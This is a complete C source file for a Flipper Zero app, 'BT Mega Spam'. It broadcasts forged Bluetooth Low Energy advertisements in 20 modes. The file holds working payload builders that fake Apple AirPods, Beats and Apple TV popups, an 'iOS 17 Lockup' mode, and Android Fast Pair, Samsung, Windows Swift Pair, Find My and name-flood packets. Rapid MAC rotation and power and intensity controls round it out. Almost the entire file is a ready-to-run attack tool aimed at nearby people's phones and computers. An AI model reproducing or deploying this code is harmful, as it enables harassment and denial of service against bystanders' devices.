/* BT Mega Spam - 20-mode BLE spammer for Flipper Zero. Single-file build.
 * Uses the official furi_hal_bt_extra_beacon API.
 * Payload layouts: ECTO-1A (AppleJuice), Willy-JL / Spooks4576 (Xtreme ble_spam),
 * simondankelmann (Bluetooth-LE-Spam), dwgx (MAC rotation idea).
 * Apple modes keep a stable MAC (iOS needs repeats to render the card),
 * Android/Samsung/Windows modes rotate the MAC every packet.
 */

#include <furi.h>
#include <furi_hal.h>
#include <furi_hal_bt.h>
#include <furi_hal_power.h>
#include <furi_hal_random.h>
#include <extra_beacon.h>
#include <gui/gui.h>
#include <gui/elements.h>
#include <notification/notification.h>
#include <notification/notification_messages.h>
#include <bt/bt_service/bt.h>
#include <stdio.h>
#include <string.h>

#define TAG "BtMegaSpam"
#define SPAM_MAX_PACKET 31
#define SPAM_MODE_COUNT 20
#define INTENSITY_COUNT 4

typedef enum {
    ModeKindPair,
    ModeKindNearby,
    ModeKindFastPair,
    ModeKindEasySetup,
    ModeKindSwiftPair,
    ModeKindFindMy,
    ModeKindNameFlood,
    ModeKindSink,
} ModeKind;

typedef struct {
    const char* name;
    ModeKind kind;
    uint8_t param;
    uint8_t tag; /* nearby action auth tag byte 0 */
} SpamMode;

/* param: model id for pair, action id for nearby, role for easysetup */
static const SpamMode modes[SPAM_MODE_COUNT] = {
    {"ALL / SINK",       ModeKindSink,      0x00, 0x00},
    {"AirPods Pro",      ModeKindPair,      0x0E, 0x00},
    {"AirPods 3",        ModeKindPair,      0x13, 0x00},
    {"AirPods Pro 2",    ModeKindPair,      0x14, 0x00},
    {"AirPods Max",      ModeKindPair,      0x0A, 0x00},
    {"AirPods 2",        ModeKindPair,      0x0F, 0x00},
    {"Beats Solo Pro",   ModeKindPair,      0x0C, 0x00},
    {"Beats Buds",       ModeKindPair,      0x11, 0x00},
    {"New iPhone",       ModeKindNearby,    0x09, 0x60},
    {"Apple TV",         ModeKindNearby,    0x27, 0x60},
    {"Apple TV Setup",   ModeKindNearby,    0x01, 0x60},
    {"HomePod Setup",    ModeKindNearby,    0x0B, 0x60},
    {"Apple Watch",      ModeKindNearby,    0x0D, 0x60},
    {"iOS 17 Lockup",    ModeKindPair,      0x02, 0x01},
    {"Android FastPair", ModeKindFastPair,  0x00, 0x00},
    {"Samsung Buds",     ModeKindEasySetup, 0x0E, 0x00},
    {"Samsung Watch",    ModeKindEasySetup, 0x0F, 0x00},
    {"Windows SwiftPair", ModeKindSwiftPair, 0x00, 0x00},
    {"Find My",          ModeKindFindMy,    0x10, 0x00},
    {"Name Flood",       ModeKindNameFlood, 0x00, 0x00},
};

static const char* flood_names[] = {
    "AirPods Pro", "Galaxy Buds", "Free WiFi", "Samsung TV", "JBL Flip 6",
    "Pixel Buds", "Tesla Model 3", "Mi Band 8", "Sony WH-1000XM5",
    "Xbox Controller", "Tile Mate", "SmartTag2",
};

/* ---------- builders ---------- */

/* Apple proximity pair. prefix 0x01/0x02 = lockup, 0x07/model = device popup */
static uint8_t build_pair(uint8_t prefix, uint8_t model, uint8_t* out) {
    static const uint8_t base[31] = {
        0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x07, 0x0E, 0x20, 0x75, 0xAA,
        0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[6] = prefix;
    out[7] = model;
    return sizeof(base);
}

/* Apple nearby action: 04 04 2a 00 00 00 block + 0f 05 c1 <action> <tag 3> */
static uint8_t build_nearby(uint8_t action, uint8_t tag0, uint8_t* out) {
    static const uint8_t base[23] = {
        0x16, 0xFF, 0x4C, 0x00, 0x04, 0x04, 0x2A, 0x00, 0x00, 0x00, 0x0F,
        0x05, 0xC1, 0x09, 0x60, 0x4C, 0x95, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[13] = action;
    out[14] = tag0;
    return sizeof(base);
}

static uint8_t build_fastpair(uint8_t* out) {
    uint8_t model[3];
    furi_hal_random_fill_buf(model, sizeof(model));
    const uint8_t pkt[12] = {
        0x03, 0x03, 0x2C, 0xFE, 0x06, 0x16, 0x2C, 0xFE,
        model[0], model[1], model[2], 0x00,
    };
    memcpy(out, pkt, sizeof(pkt));
    return sizeof(pkt);
}

static uint8_t build_easysetup(uint8_t role, uint8_t* out) {
    uint8_t pkt[28] = {
        0x1B, 0xFF, 0x75, 0x00, 0x01, 0x00, 0x02, 0x00, 0x01, 0x01,
        0xFF, 0x00, 0x00, 0x43, 0x02, role,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    furi_hal_random_fill_buf(&pkt[16], 4);
    memcpy(out, pkt, sizeof(pkt));
    return sizeof(pkt);
}

static uint8_t build_swiftpair(uint8_t* out) {
    static const char* names[] = {"Flip", "AirPods", "MX Keys", "Xbox Pad"};
    const char* n = names[furi_hal_random_get() % COUNT_OF(names)];
    uint8_t nl = (uint8_t)strlen(n);
    uint8_t i = 0;
    out[i++] = 0x03;
    out[i++] = 0x03;
    out[i++] = 0x53;
    out[i++] = 0xFE;
    out[i++] = (uint8_t)(nl + 5);
    out[i++] = 0x16;
    out[i++] = 0x53;
    out[i++] = 0xFE;
    out[i++] = 0x01;
    out[i++] = 0x06;
    memcpy(&out[i], n, nl);
    i += nl;
    return i;
}

static uint8_t build_findmy(uint8_t status, uint8_t* out) {
    const uint8_t head[8] = {0x1E, 0xFF, 0x4C, 0x00, 0x12, 0x19, 0x10, status};
    memcpy(out, head, sizeof(head));
    furi_hal_random_fill_buf(&out[8], SPAM_MAX_PACKET - 8);
    return SPAM_MAX_PACKET;
}

static uint8_t build_nameflood(uint8_t* out) {
    const char* n = flood_names[furi_hal_random_get() % COUNT_OF(flood_names)];
    uint8_t nl = (uint8_t)strlen(n);
    if(nl > 26) nl = 26;
    uint8_t i = 0;
    out[i++] = 0x02;
    out[i++] = 0x01;
    out[i++] = 0x06;
    out[i++] = (uint8_t)(nl + 1);
    out[i++] = 0x09;
    memcpy(&out[i], n, nl);
    i += nl;
    return i;
}

static uint8_t payload_build(uint8_t mode_index, uint8_t* out) {
    if(mode_index >= SPAM_MODE_COUNT) mode_index = 0;
    const SpamMode* m = &modes[mode_index];

    switch(m->kind) {
    case ModeKindPair:
        return build_pair(m->tag ? m->tag : 0x07, m->param, out);
    case ModeKindNearby:
        return build_nearby(m->param, m->tag, out);
    case ModeKindFastPair:
        return build_fastpair(out);
    case ModeKindEasySetup:
        return build_easysetup(m->param, out);
    case ModeKindSwiftPair:
        return build_swiftpair(out);
    case ModeKindFindMy:
        return build_findmy(m->param, out);
    case ModeKindNameFlood:
        return build_nameflood(out);
    case ModeKindSink:
    default: {
        uint8_t pick = 1 + (uint8_t)(furi_hal_random_get() % (SPAM_MODE_COUNT - 1));
        return payload_build(pick, out);
    }
    }
}

/* Apple popups need a stable MAC, everyone else wants a fresh one per packet */
static bool mode_needs_stable_mac(uint8_t mode_index) {
    ModeKind k = modes[mode_index].kind;
    return k == ModeKindPair || k == ModeKindNearby;
}

/* ---------- state ---------- */

typedef struct {
    Gui* gui;
    ViewPort* view_port;
    FuriTimer* anim_timer;
    FuriThread* thread;
    FuriMutex* mutex;
    NotificationApp* notification;
    Bt* bt;

    GapExtraBeaconConfig base_config;

    volatile bool running;
    volatile bool exiting;
    uint8_t mode;
    uint8_t intensity;
    uint8_t power;
    uint32_t sent;
    uint32_t start_tick;
    uint8_t phase;
} SpamApp;

static const char* intensity_labels[INTENSITY_COUNT] = {"SOFT", "NORMAL", "HARD", "TURBO"};
static const uint16_t intensity_ms[INTENSITY_COUNT] = {200, 100, 50, 20};
static const uint8_t intensity_burst[INTENSITY_COUNT] = {1, 1, 1, 2};

static const struct {
    const char* label;
    GapAdvPowerLevelInd level;
} powers[] = {
    {"MAX", GapAdvPowerLevel_6dBm},
    {"+4", GapAdvPowerLevel_4dBm},
    {"0", GapAdvPowerLevel_0dBm},
    {"-8", GapAdvPowerLevel_Neg8_85dBm},
    {"-20", GapAdvPowerLevel_Neg19_75dBm},
};
#define POWER_COUNT COUNT_OF(powers)

/* ---------- drawing ---------- */

static void draw_text_fit(
    Canvas* canvas,
    uint8_t x,
    uint8_t y,
    const char* str,
    uint8_t max_w,
    Font font) {
    canvas_set_font(canvas, font);
    if(canvas_string_width(canvas, str) <= max_w) {
        canvas_draw_str(canvas, x, y, str);
        return;
    }
    char buf[24];
    size_t len = strlen(str);
    if(len > sizeof(buf) - 1) len = sizeof(buf) - 1;
    memcpy(buf, str, len);
    buf[len] = 0;
    while(len > 0 && canvas_string_width(canvas, buf) > max_w) {
        len--;
        buf[len] = 0;
    }
    canvas_draw_str(canvas, x, y, buf);
}

static void draw_bt_rune(Canvas* canvas, uint8_t cx, uint8_t cy) {
    canvas_draw_line(canvas, cx, cy - 7, cx, cy + 7);
    canvas_draw_line(canvas, cx, cy - 7, cx + 4, cy - 3);
    canvas_draw_line(canvas, cx + 4, cy - 3, cx - 4, cy + 3);
    canvas_draw_line(canvas, cx, cy + 7, cx + 4, cy + 3);
    canvas_draw_line(canvas, cx + 4, cy + 3, cx - 4, cy - 3);
}

static void draw_waves(Canvas* canvas, uint8_t cx, uint8_t cy, uint8_t phase) {
    for(uint8_t i = 0; i < 3; i++) {
        uint8_t r = 9 + ((phase + i * 5) % 15);
        canvas_draw_circle(canvas, cx, cy, r);
    }
}

static void draw_battery(Canvas* canvas, uint8_t pct) {
    canvas_draw_frame(canvas, 112, 2, 13, 8);
    canvas_draw_box(canvas, 125, 4, 2, 4);
    uint8_t fill = (uint8_t)((pct * 9) / 100);
    if(fill) canvas_draw_box(canvas, 113, 3, fill, 6);
}

static void draw_bars(Canvas* canvas, uint8_t x, uint8_t y, uint8_t level) {
    for(uint8_t i = 0; i < INTENSITY_COUNT; i++) {
        uint8_t h = 3 + i * 2;
        if(i < level + 1) {
            canvas_draw_box(canvas, x + i * 4, y - h, 3, h);
        } else {
            canvas_draw_frame(canvas, x + i * 4, y - h, 3, h);
        }
    }
}

static void draw_callback(Canvas* canvas, void* ctx) {
    SpamApp* app = ctx;
    furi_mutex_acquire(app->mutex, FuriWaitForever);

    bool running = app->running;
    uint8_t mode = app->mode;
    uint8_t intensity = app->intensity;
    uint8_t power = app->power;

    canvas_set_color(canvas, ColorWhite);
    canvas_draw_box(canvas, 0, 0, 128, 64);

    canvas_set_color(canvas, ColorBlack);
    canvas_draw_box(canvas, 0, 0, 128, 12);
    canvas_set_color(canvas, ColorWhite);
    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str(canvas, 3, 10, "BT MEGA SPAM");
    draw_battery(canvas, furi_hal_power_get_pct());
    canvas_set_color(canvas, ColorBlack);

    if(running) draw_waves(canvas, 16, 26, app->phase);
    draw_bt_rune(canvas, 16, 26);
    if(running) {
        canvas_draw_disc(canvas, 16, 26, 2);
    } else {
        canvas_invert_color(canvas);
        canvas_draw_disc(canvas, 16, 26, 2);
        canvas_invert_color(canvas);
    }

    draw_text_fit(canvas, 32, 23, modes[mode].name, 78, FontPrimary);

    char idx[12];
    snprintf(idx, sizeof(idx), "%02u/%02u", mode + 1, SPAM_MODE_COUNT);
    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str_aligned(canvas, 126, 33, AlignRight, AlignBottom, idx);

    draw_bars(canvas, 34, 35, intensity);
    draw_text_fit(canvas, 52, 33, intensity_labels[intensity], 40, FontSecondary);

    canvas_draw_line(canvas, 3, 38, 125, 38);

    uint32_t pps = 0;
    if(running && app->start_tick) {
        uint32_t dt = (furi_get_tick() - app->start_tick) / 1000;
        if(dt > 0) pps = app->sent / dt;
    }
    char line[40];
    snprintf(line, sizeof(line), "TX %s  %lup/s", powers[power].label, (unsigned long)pps);
    draw_text_fit(canvas, 3, 47, line, 122, FontSecondary);

    elements_button_left(canvas, "mode");
    elements_button_center(canvas, running ? "STOP" : "START");
    elements_button_right(canvas, "mode");

    furi_mutex_release(app->mutex);
}

/* ---------- worker ---------- */

static void send_packet(SpamApp* app, uint8_t* packet, uint16_t iv, uint8_t power, bool rotate_mac) {
    GapExtraBeaconConfig cfg = app->base_config;
    cfg.adv_power_level = powers[power].level;
    cfg.min_adv_interval_ms = iv;
    cfg.max_adv_interval_ms = iv + iv / 2;
    if(rotate_mac) furi_hal_random_fill_buf(cfg.address, sizeof(cfg.address));

    uint8_t len = payload_build(app->mode, packet);

    if(!furi_hal_bt_extra_beacon_set_config(&cfg)) {
        FURI_LOG_E(TAG, "set_config failed");
    }
    if(!furi_hal_bt_extra_beacon_set_data(packet, len)) {
        FURI_LOG_E(TAG, "set_data failed");
    }
    if(!furi_hal_bt_extra_beacon_start()) {
        FURI_LOG_E(TAG, "start failed");
    }
}

static int32_t spam_thread(void* ctx) {
    SpamApp* app = ctx;
    uint8_t packet[SPAM_MAX_PACKET];
    uint8_t mac_cycle = 0;
    bool stable_mac = mode_needs_stable_mac(app->mode);

    while(app->running) {
        uint8_t intensity = app->intensity;
        uint8_t burst = intensity_burst[intensity];
        uint16_t slice = intensity_ms[intensity] / burst;

        for(uint8_t b = 0; b < burst; b++) {
            if(!app->running) break;

            bool rotate = !stable_mac || (++mac_cycle >= 50);
            if(mac_cycle >= 50) mac_cycle = 0;

            furi_mutex_acquire(app->mutex, FuriWaitForever);
            send_packet(app, packet, slice, app->power, rotate);
            app->sent++;
            furi_mutex_release(app->mutex);

            furi_thread_flags_wait(1, FuriFlagWaitAny, slice);
            furi_hal_bt_extra_beacon_stop();
        }

        stable_mac = mode_needs_stable_mac(app->mode);
        if(stable_mac) mac_cycle = 0;
    }

    return 0;
}

/* ---------- control ---------- */

static void start_spam(SpamApp* app) {
    if(app->running) return;
    app->sent = 0;
    app->start_tick = furi_get_tick();
    app->running = true;
    notification_message(app->notification, &sequence_display_backlight_enforce_on);
    notification_message(app->notification, &sequence_blink_start_cyan);
    furi_thread_start(app->thread);
}

static void stop_spam(SpamApp* app) {
    if(!app->running) return;
    app->running = false;
    furi_thread_flags_set(furi_thread_get_id(app->thread), 1);
    furi_thread_join(app->thread);
    notification_message(app->notification, &sequence_blink_stop);
    notification_message(app->notification, &sequence_display_backlight_enforce_auto);
}

static void restart_spam(SpamApp* app) {
    bool was_running = app->running;
    stop_spam(app);
    if(was_running) start_spam(app);
}

static void input_callback(InputEvent* event, void* ctx) {
    SpamApp* app = ctx;
    bool changed = true;

    furi_mutex_acquire(app->mutex, FuriWaitForever);

    switch(event->type) {
    case InputTypeShort:
        switch(event->key) {
        case InputKeyOk:
            if(app->running) {
                furi_mutex_release(app->mutex);
                stop_spam(app);
                view_port_update(app->view_port);
                return;
            }
            start_spam(app);
            break;
        case InputKeyLeft:
            app->mode = (app->mode + SPAM_MODE_COUNT - 1) % SPAM_MODE_COUNT;
            break;
        case InputKeyRight:
            app->mode = (app->mode + 1) % SPAM_MODE_COUNT;
            break;
        case InputKeyUp:
            app->intensity = (app->intensity + 1) % INTENSITY_COUNT;
            break;
        case InputKeyDown:
            app->intensity = (app->intensity + INTENSITY_COUNT - 1) % INTENSITY_COUNT;
            break;
        case InputKeyBack:
            app->exiting = true;
            furi_mutex_release(app->mutex);
            return;
        default:
            changed = false;
            break;
        }
        break;

    case InputTypeLong:
        if(event->key == InputKeyUp) {
            app->power = (app->power + 1) % POWER_COUNT;
        } else if(event->key == InputKeyDown) {
            app->power = (app->power + POWER_COUNT - 1) % POWER_COUNT;
        } else {
            changed = false;
        }
        break;

    case InputTypeRepeat:
        if(event->key == InputKeyLeft) {
            app->mode = (app->mode + SPAM_MODE_COUNT - 1) % SPAM_MODE_COUNT;
        } else if(event->key == InputKeyRight) {
            app->mode = (app->mode + 1) % SPAM_MODE_COUNT;
        } else {
            changed = false;
        }
        break;

    default:
        changed = false;
        break;
    }

    bool need_restart = changed && app->running &&
                        (event->key == InputKeyLeft || event->key == InputKeyRight ||
                         event->key == InputKeyUp || event->key == InputKeyDown);

    furi_mutex_release(app->mutex);

    if(need_restart) restart_spam(app);
    if(changed) view_port_update(app->view_port);
}

static void anim_timer_callback(void* ctx) {
    SpamApp* app = ctx;
    app->phase = (app->phase + 1) % 60;
    view_port_update(app->view_port);
}

/* ---------- entry ---------- */

int32_t bt_mega_spam_app(void* p) {
    UNUSED(p);

    GapExtraBeaconConfig prev_cfg;
    const GapExtraBeaconConfig* prev_ptr = furi_hal_bt_extra_beacon_get_config();
    if(prev_ptr) memcpy(&prev_cfg, prev_ptr, sizeof(prev_cfg));
    uint8_t prev_data[EXTRA_BEACON_MAX_DATA_SIZE];
    uint8_t prev_len = furi_hal_bt_extra_beacon_get_data(prev_data);
    bool prev_active = furi_hal_bt_extra_beacon_is_active();

    SpamApp* app = malloc(sizeof(SpamApp));
    memset(app, 0, sizeof(SpamApp));
    app->mutex = furi_mutex_alloc(FuriMutexTypeNormal);

    app->bt = furi_record_open(RECORD_BT);
    bt_disconnect(app->bt);
    furi_hal_bt_ensure_c2_mode(BleGlueC2ModeStack);

    app->base_config.adv_channel_map = GapAdvChannelMapAll;
    app->base_config.adv_power_level = GapAdvPowerLevel_6dBm;
    app->base_config.address_type = GapAddressTypeRandom;
    app->base_config.min_adv_interval_ms = 100;
    app->base_config.max_adv_interval_ms = 150;
    furi_hal_random_fill_buf(app->base_config.address, 6);

    app->power = 0;
    app->intensity = 1;
    app->mode = 1;

    app->notification = furi_record_open(RECORD_NOTIFICATION);
    app->thread = furi_thread_alloc_ex("BtMegaSpam", 3072, spam_thread, app);

    app->view_port = view_port_alloc();
    view_port_draw_callback_set(app->view_port, draw_callback, app);
    view_port_input_callback_set(app->view_port, input_callback, app);

    app->gui = furi_record_open(RECORD_GUI);
    gui_add_view_port(app->gui, app->view_port, GuiLayerFullscreen);

    app->anim_timer = furi_timer_alloc(anim_timer_callback, FuriTimerTypePeriodic, app);
    furi_timer_start(app->anim_timer, 100);

    while(!app->exiting) {
        furi_delay_ms(100);
    }

    furi_timer_stop(app->anim_timer);
    furi_timer_free(app->anim_timer);

    stop_spam(app);

    gui_remove_view_port(app->gui, app->view_port);
    view_port_free(app->view_port);
    furi_record_close(RECORD_GUI);
    furi_record_close(RECORD_NOTIFICATION);

    furi_thread_free(app->thread);

    if(furi_hal_bt_extra_beacon_is_active()) furi_hal_bt_extra_beacon_stop();
    if(prev_ptr) furi_hal_bt_extra_beacon_set_config(&prev_cfg);
    furi_hal_bt_extra_beacon_set_data(prev_data, prev_len);
    if(prev_active) furi_hal_bt_extra_beacon_start();

    furi_record_close(RECORD_BT);
    furi_mutex_free(app->mutex);
    free(app);
    return 0;
}
